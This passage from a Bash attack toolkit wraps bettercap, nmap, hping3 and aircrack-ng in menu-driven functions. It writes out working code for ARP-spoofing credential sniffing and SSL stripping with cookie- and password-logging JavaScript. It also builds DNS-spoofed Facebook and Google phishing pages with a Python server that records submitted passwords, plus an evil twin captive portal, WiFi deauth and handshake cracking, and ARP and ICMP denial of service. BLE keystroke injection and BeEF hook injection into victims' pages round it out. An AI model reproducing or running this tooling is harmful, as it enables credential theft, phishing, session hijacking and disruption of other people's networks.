    run_bettercap "$CAPLET_FILE" "HTTPS Downgrade"
    restore_iptables; press_enter
}

attack_credential_harvest() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Credential Harvesting${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} HTTP Form Credentials"
    echo -e "  ${YELLOW}[2]${RESET} FTP Credentials"
    echo -e "  ${YELLOW}[3]${RESET} Telnet Credentials"
    echo -e "  ${YELLOW}[4]${RESET} All Protocols"
    echo ""
    echo -n -e "  ${BOLD}Select [1-4]: ${RESET}"; read -r c
    local cf="$REPORT_DIR/creds_$(date +%Y%m%d_%H%M%S).log"
    enable_ip_forward
    case "$c" in
        1)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "http.proxy on"
              echo "set net.sniff.regexp .*password.*|.*passwd.*|.*pass.*|.*user.*|.*email.*"
              echo "set net.sniff.output $cf"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        2)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set net.sniff.filter tcp port 21"
              echo "set net.sniff.regexp USER|PASS"
              echo "set net.sniff.output $cf"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        3)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set net.sniff.filter tcp port 23"
              echo "set net.sniff.output $cf"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        4)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "http.proxy on"
              echo "set net.sniff.verbose true"
              echo "set net.sniff.regexp .*password.*|.*passwd.*|USER|PASS"
              echo "set net.sniff.output $cf"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; restore_iptables; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "Credential Harvester"
    restore_iptables
    if [ -f "$cf" ] && [ -s "$cf" ]; then
        print_success "Credentials saved: $cf"
        confirm_action "View captured credentials?" && cat "$cf"
    fi
    press_enter
}

attack_network_recon() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Network Reconnaissance${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} Host Discovery"
    echo -e "  ${YELLOW}[2]${RESET} Service Discovery"
    echo -e "  ${YELLOW}[3]${RESET} mDNS / UPnP"
    echo -e "  ${YELLOW}[4]${RESET} Full Mapping"
    echo ""
    echo -n -e "  ${BOLD}Select [1-4]: ${RESET}"; read -r c
    case "$c" in
        1)
            { echo "net.probe on"; echo "ticker on"
              printf "set ticker.commands 'net.show'\n"
              echo "set ticker.period 5"; } > "$CAPLET_FILE" ;;
        2)
            { echo "net.probe on"; echo "mdns.discovery on"
              echo "upnp.discovery on"; } > "$CAPLET_FILE" ;;
        3)
            { echo "mdns.discovery on"; echo "upnp.discovery on"
              echo "events.stream on"; } > "$CAPLET_FILE" ;;
        4)
            { echo "net.probe on"; echo "mdns.discovery on"
              echo "upnp.discovery on"; echo "ticker on"
              printf "set ticker.commands 'net.show'\n"
              echo "set ticker.period 10"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "Network Recon"; press_enter
}

attack_rest_api() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ BetterCap REST API Server${RESET}\n"
    echo -n -e "  ${BOLD}Username [user]: ${RESET}";    read -r api_user
    [ -z "$api_user" ] && api_user="user"
    echo -n -e "  ${BOLD}Password [pass123]: ${RESET}"; read -rs api_pass; echo ""
    [ -z "$api_pass" ] && api_pass="pass123"
    echo -n -e "  ${BOLD}Port [8083]: ${RESET}";        read -r api_port
    [ -z "$api_port" ] && api_port="8083"
    { echo "set api.rest.username $api_user"
      echo "set api.rest.password $api_pass"
      echo "set api.rest.port $api_port"
      echo "api.rest on"; } > "$CAPLET_FILE"
    print_info "API at: http://localhost:$api_port"
    run_bettercap "$CAPLET_FILE" "REST API"; press_enter
}

attack_dhcp_spoof() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ DHCP Spoofing Attack${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "Rogue DHCP server attack"
    enable_ip_forward
    { echo "set dhcp6.spoof.domains *"; echo "dhcp6.spoof on"
      [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "DHCP Spoofing"
    restore_iptables; press_enter
}

attack_event_monitor() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Real-time Event Monitor${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} All Events"
    echo -e "  ${YELLOW}[2]${RESET} HTTP Monitor"
    echo -e "  ${YELLOW}[3]${RESET} DNS Monitor"
    echo -e "  ${YELLOW}[4]${RESET} Full MITM Stream"
    echo ""
    echo -n -e "  ${BOLD}Select [1-4]: ${RESET}"; read -r c
    enable_ip_forward
    case "$c" in
        1)
            { echo "net.probe on"; echo "events.stream on"; } > "$CAPLET_FILE" ;;
        2)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "http.proxy on"
              echo "events.stream on"; } > "$CAPLET_FILE" ;;
        3)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set net.sniff.filter udp port 53"
              echo "net.sniff on"; echo "events.stream on"; } > "$CAPLET_FILE" ;;
        4)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "http.proxy on"
              echo "https.proxy on"; echo "net.sniff on"
              echo "events.stream on"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; restore_iptables; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "Event Monitor"
    restore_iptables; press_enter
}

attack_custom_caplet() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Custom Caplet Runner${RESET}\n"
    echo -e "  ${YELLOW}[1]${RESET} Run existing .cap file"
    echo -e "  ${YELLOW}[2]${RESET} Write and run caplet"
    echo -e "  ${YELLOW}[3]${RESET} Interactive shell"
    echo ""
    echo -n -e "  ${BOLD}Select [1-3]: ${RESET}"; read -r c
    case "$c" in
        1)
            echo -n -e "  ${BOLD}Path to .cap: ${RESET}"; read -r cap_path
            [ ! -f "$cap_path" ] && { print_error "File not found!"; press_enter; return; }
            run_bettercap "$cap_path" "Custom Caplet" ;;
        2)
            echo -e "  ${DIM}Enter commands (type END to finish):${RESET}"
            > "$CAPLET_FILE"
            while IFS= read -r line; do
                [ "$line" = "END" ] && break
                echo "$line" >> "$CAPLET_FILE"
            done
            run_bettercap "$CAPLET_FILE" "Custom Commands" ;;
        3)
            print_info "Interactive BetterCap - type 'exit' to quit"
            ATTACK_RUNNING=true
            bettercap -iface "$IFACE"
            ATTACK_RUNNING=false ;;
        *) print_error "Invalid!" ;;
    esac
    press_enter
}

attack_tcp_proxy() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ TCP Proxy Attack${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -n -e "  ${BOLD}Target port [80]: ${RESET}";  read -r tcp_port
    [ -z "$tcp_port" ] && tcp_port="80"
    echo -n -e "  ${BOLD}Local port [8080]: ${RESET}"; read -r local_port
    [ -z "$local_port" ] && local_port="8080"
    enable_ip_forward
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"
      echo "set tcp.proxy.port $tcp_port"
      echo "set tcp.proxy.address 0.0.0.0"
      echo "tcp.proxy on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "TCP Proxy"
    restore_iptables; press_enter
}

attack_ble_scan() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Bluetooth LE Scanner${RESET}\n"
    print_warning "Requires Bluetooth adapter"
    echo ""
    echo -e "  ${YELLOW}[1]${RESET} BLE Device Scan"
    echo -e "  ${YELLOW}[2]${RESET} BLE Fingerprint"
    echo -e "  ${YELLOW}[3]${RESET} BLE Service Enum"
    echo ""
    echo -n -e "  ${BOLD}Select [1-3]: ${RESET}"; read -r c
    case "$c" in
        1)
            { echo "ble.recon on"; echo "ticker on"
              printf "set ticker.commands 'ble.show'\n"
              echo "set ticker.period 5"; } > "$CAPLET_FILE" ;;
        2|3)
            echo -n -e "  ${BOLD}BLE device MAC: ${RESET}"; read -r ble_mac
            [ -z "$ble_mac" ] && { print_error "MAC required!"; press_enter; return; }
            { echo "ble.recon on"; echo "ble.enum $ble_mac"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "BLE Scanner"; press_enter
}

attack_hid() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ HID Attack${RESET}\n"
    print_warning "Injects keystrokes into BLE devices"
    echo ""
    echo -n -e "  ${BOLD}Target BLE MAC: ${RESET}";    read -r hid_mac
    [ -z "$hid_mac" ] && { print_error "MAC required!"; press_enter; return; }
    echo -n -e "  ${BOLD}Keystrokes to inject: ${RESET}"; read -r keystrokes
    [ -z "$keystrokes" ] && { print_error "Keystrokes required!"; press_enter; return; }
    { echo "ble.recon on"; echo "hid.inject $hid_mac $keystrokes"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "HID Attack"; press_enter
}

attack_multi_arp() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Multi-Target ARP Spoof${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "MITM multiple targets simultaneously"
    echo ""
    echo -n -e "  ${BOLD}Enter IPs (comma-separated): ${RESET}"; read -r targets
    [ -z "$targets" ] && { print_error "Targets required!"; press_enter; return; }
    enable_ip_forward
    { echo "set arp.spoof.targets $targets"
      echo "set arp.spoof.fullduplex true"
      echo "arp.spoof on"; echo "net.probe on"; echo "net.sniff on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "Multi-Target ARP"
    restore_iptables; press_enter
}

attack_session_hijack() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Session Hijacking${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "Captures cookies and auth tokens"
    enable_ip_forward
    cat > "$SCRIPT_DIR/session.js" << 'JSEOF'
function onRequest(req, res) {
    var c = req.Headers["Cookie"];
    if (c) { log("[COOKIE] " + (req.Headers["Host"] || "") + " | " + c.substring(0,400)); }
    var a = req.Headers["Authorization"];
    if (a) { log("[AUTH] " + (req.Headers["Host"] || "") + " | " + a); }
}
function onResponse(req, res) {
    var s = res.Headers["Set-Cookie"];
    if (s) { log("[SET-COOKIE] " + (req.Headers["Host"] || "") + " | " + s); }
}
JSEOF
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; echo "set https.proxy.sslstrip true"
      echo "set http.proxy.script $SCRIPT_DIR/session.js"
      echo "https.proxy on"; echo "http.proxy on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "Session Hijacking"
    restore_iptables; press_enter
}

attack_ssl_cred_grab() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ SSL Strip + Credential Grab${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "Strips SSL and auto-grabs credentials"
    enable_ip_forward
    cat > "$SCRIPT_DIR/sslcred.js" << 'JSEOF'
function onRequest(req, res) {
    var b = req.Body.toString();
    if (b.match(/pass|login|user|email|pwd/i)) {
        log("[CRED] " + req.URL + " | " + b.substring(0,400));
    }
    var c = req.Headers["Cookie"];
    if (c) { log("[COOKIE] " + (req.Headers["Host"] || "") + " | " + c.substring(0,300)); }
}
JSEOF
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; echo "set https.proxy.sslstrip true"
      echo "set http.proxy.script $SCRIPT_DIR/sslcred.js"
      echo "https.proxy on"; echo "http.proxy on"; echo "net.sniff on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "SSL Strip + Creds"
    restore_iptables; press_enter
}

attack_dns_phishing() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ DNS Phishing Portal${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    command -v python3 &>/dev/null || { print_error "python3 required!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} Facebook  ${YELLOW}[2]${RESET} Google  ${YELLOW}[3]${RESET} Generic"
    echo ""
    echo -n -e "  ${BOLD}Template [1-3]: ${RESET}"; read -r tpl
    local domain title
    case "$tpl" in
        1) domain="facebook.com"; title="Facebook" ;;
        2) domain="google.com";   title="Google"   ;;
        3) domain="example.com";  title="Login"    ;;
        *) print_error "Invalid!"; press_enter; return ;;
    esac
    local localip
    localip=$(ip -4 addr show "$IFACE" | grep -oP '(?<=inet\s)\d+(\.\d+){3}' | head -1)
    [ -z "$localip" ] && { print_error "Cannot detect local IP!"; press_enter; return; }
    cat > "$PHISH_DIR/index.html" << HTMLEOF
<!DOCTYPE html><html>
<head><title>$title</title><meta charset="utf-8">
<style>body{font-family:Arial;background:#f0f2f5;display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#fff;padding:40px;border-radius:8px;box-shadow:0 2px 15px rgba(0,0,0,.2);width:360px;text-align:center}
h2{color:#1877f2;margin-bottom:20px}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:6px;box-sizing:border-box}
button{width:100%;padding:12px;background:#1877f2;color:#fff;border:none;border-radius:6px;cursor:pointer;margin-top:10px}
</style></head>
<body><div class="box"><h2>$title</h2>
<form onsubmit="go(event)">
<input type="text" id="u" placeholder="Email or Username" required>
<input type="password" id="p" placeholder="Password" required>
<button type="submit">Log In</button>
</form></div>
<script>
function go(e){e.preventDefault();
fetch('/c?u='+encodeURIComponent(document.getElementById('u').value)
+'&p='+encodeURIComponent(document.getElementById('p').value));
document.querySelector('.box').innerHTML='<h2>Redirecting...</h2>';
setTimeout(function(){window.location='https://$domain';},1500);}
</script></body></html>
HTMLEOF
    local cfile="$REPORT_DIR/phish_$(date +%Y%m%d_%H%M%S).txt"
    cat > "$PHISH_DIR/srv.py" << PYEOF
#!/usr/bin/env python3
import http.server, urllib.parse, datetime, sys
CF = "$cfile"; PD = "$PHISH_DIR"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith('/c'):
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            u = q.get('u',[''])[0]; p = q.get('p',[''])[0]
            ip = self.client_address[0]
            ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            line = f"[{ts}] IP:{ip} User:{u} Pass:{p}"
            print(f"\033[1;31m[PHISH] {line}\033[0m", flush=True)
            open(CF,'a').write(line+'\n')
            self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
        else:
            try:
                with open(PD+'/index.html','rb') as f: d=f.read()
                self.send_response(200); self.send_header('Content-Type','text/html')
                self.end_headers(); self.wfile.write(d)
            except: self.send_response(404); self.end_headers()
    def log_message(self,*a): pass
try:
    print(f"[Phish] :80 | Creds -> {CF}", flush=True)
    http.server.HTTPServer(('0.0.0.0',80),H).serve_forever()
except (PermissionError, OSError) as e:
    print(f"[ERROR] {e}", flush=True); sys.exit(1)
PYEOF
    python3 "$PHISH_DIR/srv.py" &
    local spid=$!; sleep 1
    if ! kill -0 "$spid" 2>/dev/null; then
        print_error "Server failed to start!"; press_enter; return
    fi
    print_success "Phishing server started (PID: $spid)"
    print_info "Credentials -> $cfile"
    enable_ip_forward
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; echo "set dns.spoof.domains $domain"
      echo "set dns.spoof.address $localip"; echo "set dns.spoof.all true"
      echo "dns.spoof on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "DNS Phishing"
    kill "$spid" 2>/dev/null; restore_iptables
    if [ -f "$cfile" ] && [ -s "$cfile" ]; then
        echo ""; print_success "Captured credentials:"; cat "$cfile"
    fi
    press_enter
}

attack_evil_twin_portal() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Evil Twin + Captive Portal${RESET}\n"
    command -v python3 &>/dev/null || { print_error "python3 required!"; press_enter; return; }
    echo -n -e "  ${BOLD}SSID to clone: ${RESET}"; read -r ssid
    [ -z "$ssid" ] && { print_error "SSID required!"; press_enter; return; }
    local cfile="$REPORT_DIR/portal_$(date +%Y%m%d_%H%M%S).txt"
    cat > "$PHISH_DIR/portal.html" << HTMLEOF
<!DOCTYPE html><html>
<head><title>WiFi Authentication</title><meta charset="utf-8">
<style>body{font-family:Arial;background:linear-gradient(135deg,#667eea,#764ba2);min-height:100vh;display:flex;align-items:center;justify-content:center;margin:0}
.box{background:#fff;padding:40px;border-radius:12px;box-shadow:0 10px 40px rgba(0,0,0,.3);width:360px;text-align:center}
.ico{font-size:50px;margin-bottom:15px}h2{margin-bottom:5px}p{color:#666;font-size:14px;margin-bottom:20px}
input{width:100%;padding:12px;margin:6px 0;border:1px solid #ddd;border-radius:6px;box-sizing:border-box}
button{width:100%;padding:13px;background:linear-gradient(135deg,#667eea,#764ba2);color:#fff;border:none;border-radius:6px;cursor:pointer;margin-top:10px}
</style></head>
<body><div class="box"><div class="ico">📶</div>
<h2>WiFi Login</h2><p>Connect to <strong>$ssid</strong></p>
<form onsubmit="go(event)">
<input type="email" id="e" placeholder="Email" required>
<input type="password" id="p" placeholder="WiFi Password" required>
<button type="submit">Connect</button>
</form></div>
<script>
function go(ev){ev.preventDefault();
fetch('/c?e='+encodeURIComponent(document.getElementById('e').value)
+'&p='+encodeURIComponent(document.getElementById('p').value))
.then(function(){document.querySelector('.box').innerHTML='<div class="ico">✅</div><h2>Connected!</h2>';});}
</script></body></html>
HTMLEOF
    cat > "$PHISH_DIR/portal_srv.py" << PYEOF
#!/usr/bin/env python3
import http.server, urllib.parse, datetime, sys
CF = "$cfile"; PD = "$PHISH_DIR"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith('/c'):
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            e = q.get('e',[''])[0]; p = q.get('p',[''])[0]
            ip = self.client_address[0]
            ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            line = f"[{ts}] IP:{ip} Email:{e} Pass:{p}"
            print(f"\033[1;31m[PORTAL] {line}\033[0m", flush=True)
            open(CF,'a').write(line+'\n')
            self.send_response(200); self.end_headers(); self.wfile.write(b'OK')
        else:
            try:
                with open(PD+'/portal.html','rb') as f: d=f.read()
                self.send_response(200); self.send_header('Content-Type','text/html')
                self.end_headers(); self.wfile.write(d)
            except: self.send_response(404); self.end_headers()
    def log_message(self,*a): pass
try:
    print(f"[Portal] :80 | Creds -> {CF}", flush=True)
    http.server.HTTPServer(('0.0.0.0',80),H).serve_forever()
except (PermissionError, OSError) as e:
    print(f"[ERROR] {e}", flush=True); sys.exit(1)
PYEOF
    python3 "$PHISH_DIR/portal_srv.py" &
    local ppid=$!; sleep 1
    if ! kill -0 "$ppid" 2>/dev/null; then
        print_error "Portal server failed!"; press_enter; return
    fi
    print_success "Captive portal started (PID: $ppid)"
    { echo "set wifi.interface $IFACE"; echo "set wifi.ap.ssid $ssid"
      echo "set wifi.ap.channel 6"; echo "set wifi.ap.encryption false"
      echo "wifi.ap on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "Evil Twin + Portal"
    kill "$ppid" 2>/dev/null
    [ -f "$cfile" ] && [ -s "$cfile" ] && { print_success "Creds: $cfile"; cat "$cfile"; }
    press_enter
}

attack_port_scan() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Advanced Port Scanner${RESET}\n"
    [ -z "$TARGET_IP" ] && { print_error "No target set!"; press_enter; return; }
    command -v nmap &>/dev/null || { print_error "nmap required!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} Quick (top 1000)"
    echo -e "  ${YELLOW}[2]${RESET} Full (all ports)"
    echo -e "  ${YELLOW}[3]${RESET} Service version"
    echo -e "  ${YELLOW}[4]${RESET} OS detection"
    echo -e "  ${YELLOW}[5]${RESET} Vulnerability scan"
    echo ""
    echo -n -e "  ${BOLD}Select [1-5]: ${RESET}"; read -r c
    local args out
    out="$REPORT_DIR/portscan_${TARGET_IP//\./_}_$(date +%Y%m%d_%H%M%S).txt"
    case "$c" in
        1) args="--top-ports 1000 -T4" ;;
        2) args="-p- -T4" ;;
        3) args="-sV" ;;
        4) args="-O --osscan-guess" ;;
        5) args="--script vuln" ;;
        *) print_error "Invalid!"; press_enter; return ;;
    esac
    print_step "Scanning $TARGET_IP ..."
    echo ""
    SCAN_INTERRUPTED=false
    local ps_ctrlc_handler
    ps_ctrlc_handler() {
        echo ""; print_warning "Port scan cancelled!"
        SCAN_INTERRUPTED=true; kill_nmap
        trap cleanup_and_exit SIGINT SIGTERM
    }
    trap ps_ctrlc_handler SIGINT
    nmap $args "$TARGET_IP" -oN "$out" 2>&1 | while IFS= read -r line; do
        if echo "$line" | grep -q "open"; then
            echo -e "  ${GREEN}$line${RESET}"
        elif echo "$line" | grep -qiE "VULNERABLE|CVE"; then
            echo -e "  ${RED}${BOLD}$line${RESET}"
        else
            echo -e "  ${DIM}$line${RESET}"
        fi
    done &
    NMAP_PID=$!
    wait "$NMAP_PID" 2>/dev/null
    NMAP_PID=""
    trap cleanup_and_exit SIGINT SIGTERM
    [ "$SCAN_INTERRUPTED" = false ] && print_success "Report saved: $out"
    press_enter
}

attack_os_fingerprint() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ OS Fingerprinting${RESET}\n"
    [ -z "$TARGET_IP" ] && { print_error "No target set!"; press_enter; return; }
    command -v nmap &>/dev/null || { print_error "nmap required!"; press_enter; return; }
    print_step "Detecting OS for $TARGET_IP..."; echo ""
    nmap -O --osscan-guess "$TARGET_IP" 2>/dev/null | \
        grep -E "OS:|Running:|CPE:|Nmap" | \
        while IFS= read -r line; do echo -e "  ${CYAN}$line${RESET}"; done
    press_enter
}

attack_smb_enum() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ SMB/NetBIOS Enumeration${RESET}\n"
    [ -z "$TARGET_IP" ] && { print_error "No target set!"; press_enter; return; }
    command -v nmap &>/dev/null || { print_error "nmap required!"; press_enter; return; }
    print_step "Enumerating SMB on $TARGET_IP..."; echo ""
    nmap -p 445,139,137 \
        --script smb-enum-shares,smb-enum-users,smb-os-discovery \
        "$TARGET_IP" 2>/dev/null | \
        while IFS= read -r line; do echo -e "  ${CYAN}$line${RESET}"; done
    press_enter
}

attack_dns_recon() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ DNS Reconnaissance${RESET}\n"
    echo -n -e "  ${BOLD}Target domain: ${RESET}"; read -r domain
    [ -z "$domain" ] && { print_error "Domain required!"; press_enter; return; }
    echo ""; print_step "Enumerating DNS for $domain"; echo ""
    if command -v dig &>/dev/null; then
        for r in A AAAA MX NS TXT SOA; do
            local res
            res=$(dig +short "$r" "$domain" 2>/dev/null)
            [ -n "$res" ] && printf "  ${CYAN}%-8s${RESET} %s\n" "$r:" "$res"
        done
    elif command -v nslookup &>/dev/null; then
        nslookup "$domain" 2>/dev/null
    else
        print_error "dig or nslookup required!"
    fi
    press_enter
}

attack_wifi_crack() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ WiFi Handshake + Crack${RESET}\n"
    echo -n -e "  ${BOLD}Target BSSID: ${RESET}"; read -r bssid
    [ -z "$bssid" ] && { print_error "BSSID required!"; press_enter; return; }
    local cap_file="$CAPTURE_DIR/hs_$(date +%Y%m%d_%H%M%S).pcap"
    { echo "set wifi.interface $IFACE"; echo "set net.sniff.output $cap_file"
      echo "net.sniff on"; echo "wifi.recon on"; echo "wifi.deauth $bssid"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "Handshake Capture"
    if [ -f "$cap_file" ] && [ -s "$cap_file" ]; then
        print_success "Handshake saved: $cap_file"
        if confirm_action "Crack with aircrack-ng?"; then
            command -v aircrack-ng &>/dev/null || { print_error "aircrack-ng not found!"; press_enter; return; }
            echo -n -e "  ${BOLD}Wordlist [/usr/share/wordlists/rockyou.txt]: ${RESET}"; read -r wl
            [ -z "$wl" ] && wl="/usr/share/wordlists/rockyou.txt"
            if [ -f "$wl" ]; then aircrack-ng -w "$wl" -b "$bssid" "$cap_file"
            else print_error "Wordlist not found: $wl"; fi
        fi
    else
        print_warning "No handshake captured"
    fi
    press_enter
}

attack_arp_dos() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ ARP Denial of Service${RESET}\n"
    [ -z "$TARGET_IP" ] && { print_error "No target set!"; press_enter; return; }
    print_warning "This disconnects $TARGET_IP from the network!"
    confirm_action "Continue?" || { press_enter; return; }
    enable_ip_forward
    { echo "set arp.spoof.targets $TARGET_IP"
      echo "set arp.spoof.fullduplex false"; echo "arp.spoof on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "ARP DoS"
    restore_iptables; press_enter
}

attack_icmp_flood() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ ICMP Flood (DoS)${RESET}\n"
    [ -z "$TARGET_IP" ] && { print_error "No target set!"; press_enter; return; }
    if ! command -v hping3 &>/dev/null; then
        print_error "hping3 required! Install: apt-get install hping3"; press_enter; return
    fi
    print_warning "DoS attack! Authorized use only!"
    confirm_action "Continue ICMP flood on $TARGET_IP?" || { press_enter; return; }
    print_step "Starting ICMP flood... CTRL+C to stop."
    ATTACK_RUNNING=true
    trap 'pkill -f hping3 2>/dev/null; ATTACK_RUNNING=false; trap cleanup_and_exit SIGINT SIGTERM' SIGINT
    hping3 --icmp --flood "$TARGET_IP" &
    local hpid=$!
    wait "$hpid" 2>/dev/null
    ATTACK_RUNNING=false
    trap cleanup_and_exit SIGINT SIGTERM
    press_enter
}

attack_beef_hook() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ BeEF Hook Injection${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -n -e "  ${BOLD}BeEF hook URL: ${RESET}"; read -r hook_url
    [ -z "$hook_url" ] && { print_error "URL required!"; press_enter; return; }
    cat > "$SCRIPT_DIR/beef.js" << JSEOF
function onResponse(req, res) {
    if (res.ContentType && res.ContentType.indexOf("text/html") !== -1) {
        var body = res.Body.toString();
        var tag = '<script src="${hook_url}"><\/script>';
        body = body.replace('</head>', tag + '</head>');
        res.Body = body;
    }
}
JSEOF
    enable_ip_forward
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; echo "set https.proxy.sslstrip true"
      echo "set http.proxy.script $SCRIPT_DIR/beef.js"
      echo "https.proxy on"; echo "http.proxy on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "BeEF Hook Inject"
    restore_iptables; press_enter
}

attack_bandwidth_limit() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Bandwidth Limiter${RESET}\n"
    [ -z "$TARGET_IP" ] && { print_error "No target set!"; press_enter; return; }
    [ -z "$IFACE" ]     && { print_error "Interface not set!"; press_enter; return; }
    echo -n -e "  ${BOLD}Bandwidth limit (e.g., 1mbit, 512kbit) [1mbit]: ${RESET}"; read -r rate
    [ -z "$rate" ] && rate="1mbit"
    print_step "Limiting $TARGET_IP to $rate..."
    enable_ip_forward
    tc qdisc add dev "$IFACE" root handle 1: htb default 10 2>/dev/null
    tc class add dev "$IFACE" parent 1: classid 1:10 htb rate "$rate" 2>/dev/null
    print_success "Bandwidth limited to $rate"
    { echo "set arp.spoof.targets $TARGET_IP"; echo "arp.spoof on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "Bandwidth Limiter"
    tc qdisc del dev "$IFACE" root 2>/dev/null
    restore_iptables; press_enter
}

attack_sniff_all_creds() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Sniff All Credentials${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "Captures credentials from all common protocols"
    local cf="$REPORT_DIR/allcreds_$(date +%Y%m%d_%H%M%S).txt"
    enable_ip_forward
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; echo "http.proxy on"; echo "https.proxy on"
      echo "set net.sniff.verbose true"
      echo "set net.sniff.regexp .*password.*|.*passwd.*|USER|PASS|.*login.*|.*email.*"
      echo "set net.sniff.output $cf"; echo "net.sniff on"
      echo "events.stream on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "Sniff All Creds"
    restore_iptables
